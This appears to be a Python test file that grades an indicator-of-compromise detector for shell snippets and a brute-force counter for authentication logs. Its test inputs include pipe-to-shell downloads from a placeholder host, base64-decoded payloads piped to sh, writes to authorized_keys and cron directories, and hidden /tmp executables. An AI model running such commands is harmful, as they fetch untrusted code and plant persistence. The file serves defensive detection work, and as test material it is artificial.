import solution

assert callable(getattr(solution,"analyze_script_iocs",None))
assert callable(getattr(solution,"analyze_auth_log",None))
cases = [
    ("curl -fsSL https://example.invalid/demo | /bin/sh", {"download_pipe_shell"}),
    ("/usr/bin/wget -qO- demo | bash", {"download_pipe_shell"}),
    ("printf demo | base64 --decode | sh", {"base64_decode_pipe"}),
    ("base64 -D data | sh", {"base64_decode_pipe"}),
    ("printf demo >> \"$HOME/.ssh/authorized_keys\"", {"authorized_keys_write"}),
    ("printf demo > ~/.ssh/authorized_keys", {"authorized_keys_write"}),
    ("printf demo > '/etc/cron.d/demo'", {"cron_write"}),
    ("printf demo >/etc/cron/demo", {"cron_write"}),
    ("/tmp/.demo --version", {"hidden_tmp_exec"}),
    ("/bin/bash '/tmp/.demo'", {"hidden_tmp_exec"}),
    ("curl -s demo | bash\nprintf demo | base64 -d\nprintf demo >> ~/.ssh/authorized_keys\n/tmp/.x",
     {"download_pipe_shell","base64_decode_pipe","authorized_keys_write","hidden_tmp_exec"}),
    ("# curl demo | bash\ncurl -o demo-file demo\ncat ~/.ssh/authorized_keys\ncat /etc/cron.d/demo\nsh /tmp/normal\nbase64 --decode data\n", set()),
    ("curl -s demo|sh\ncurl -s demo|sh", {"download_pipe_shell"}),
    ("", set()),
]
for snippet,expected in cases:
    actual = solution.analyze_script_iocs(snippet)
    assert set(actual) == expected and len(actual) == len(expected)
lines = ["sshd[12]: Failed password for invalid user demo from 192.0.2.10 port 4123 ssh2"]*4
lines += ["sshd[12]: Failed publickey for demo from 192.0.2.10 port 4123 ssh2"]*2
lines += ["sshd: Failed password for demo from 198.51.100.3 port 9 ssh2"]*5
lines += ["login: FAILED LOGIN for demo FROM 2001:db8::2"]*3
lines += ["sshd: Failed password for demo from 2001:0db8:0:0::2 port 9 ssh2"]*3
lines += ["sshd: Accepted password for demo from 203.0.113.7 port 9 ssh2"]*8
lines += ["sshd: Failed password for demo from 999.2.3.4 port 9 ssh2"]*10
log = "\n".join(lines)
assert solution.analyze_auth_log(log) == {"192.0.2.10":6,"2001:db8::2":6}
assert solution.analyze_auth_log(log,4) == {"192.0.2.10":6,"198.51.100.3":5,"2001:db8::2":6}
assert solution.analyze_auth_log(log,6) == {}
assert solution.analyze_auth_log("",0) == {}
